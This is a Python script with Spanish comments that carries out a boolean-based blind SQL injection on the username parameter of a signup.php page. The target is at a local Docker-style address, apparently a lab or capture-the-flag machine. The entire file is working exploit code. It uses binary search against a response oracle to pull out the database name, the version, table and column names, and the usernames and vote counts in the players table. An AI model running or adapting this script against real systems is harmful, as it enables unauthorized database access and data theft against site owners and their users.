#!/usr/bin/env python3
"""
Extracción de datos mediante SQL Injection ciega (oráculo booleano)
en el parámetro username de signup.php.
"""
import sys
import requests

URL = "http://172.17.0.2/signup.php"
SESSION = requests.Session()


def oracle(cond: str) -> bool:
    """Devuelve True si la condición SQL es verdadera."""
    payload = f"' OR ({cond}) -- -"
    try:
        r = SESSION.post(
            URL,
            data={"username": payload, "password": "Passw0rd!"},
            allow_redirects=False,
            timeout=15,
        )
    except requests.RequestException:
        return False
    return "ya existe" in r.text


def extract(expr: str, maxlen: int = 2048) -> str:
    """Extrae una expresión SQL carácter a carácter mediante búsqueda binaria."""
    if not oracle(f"LENGTH(IFNULL(({expr}),''))>0"):
        return ""
    lo, hi = 0, maxlen
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if oracle(f"LENGTH(IFNULL(({expr}),''))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    out = []
    for pos in range(1, lo + 1):
        lo_c, hi_c = 32, 126
        while lo_c < hi_c:
            mid = (lo_c + hi_c) // 2
            if oracle(f"ASCII(SUBSTRING(IFNULL(({expr}),''),{pos},1))>{mid}"):
                lo_c = mid + 1
            else:
                hi_c = mid
        out.append(chr(lo_c))
    return "".join(out)


def main() -> None:
    print("[*] SQLi ciega en http://172.17.0.2/signup.php (parámetro username)")
    print("[*] Oráculo booleano: la respuesta contiene 'ya existe'")
    db = extract("SELECT database()")
    ver = extract("SELECT version()")
    tables = extract(
        "SELECT GROUP_CONCAT(table_name SEPARATOR ',') "
        "FROM information_schema.tables WHERE table_schema=database()"
    )
    user_cols = extract(
        "SELECT GROUP_CONCAT(column_name SEPARATOR ',') "
        "FROM information_schema.columns WHERE table_schema=database() AND table_name='users'"
    )
    player_cols = extract(
        "SELECT GROUP_CONCAT(column_name SEPARATOR ',') "
        "FROM information_schema.columns WHERE table_schema=database() AND table_name='players'"
    )
    players = extract(
        "SELECT GROUP_CONCAT(username,':',votes SEPARATOR ', ') FROM players"
    )
    print(f"[+] Base de datos     : {db}")
    print(f"[+] Versión           : {ver}")
    print(f"[+] Tablas            : {tables}")
    print(f"[+] Columnas users    : {user_cols}")
    print(f"[+] Columnas players  : {player_cols}")
    print(f"[+] Contenido players : {players}")


if __name__ == "__main__":
    main()
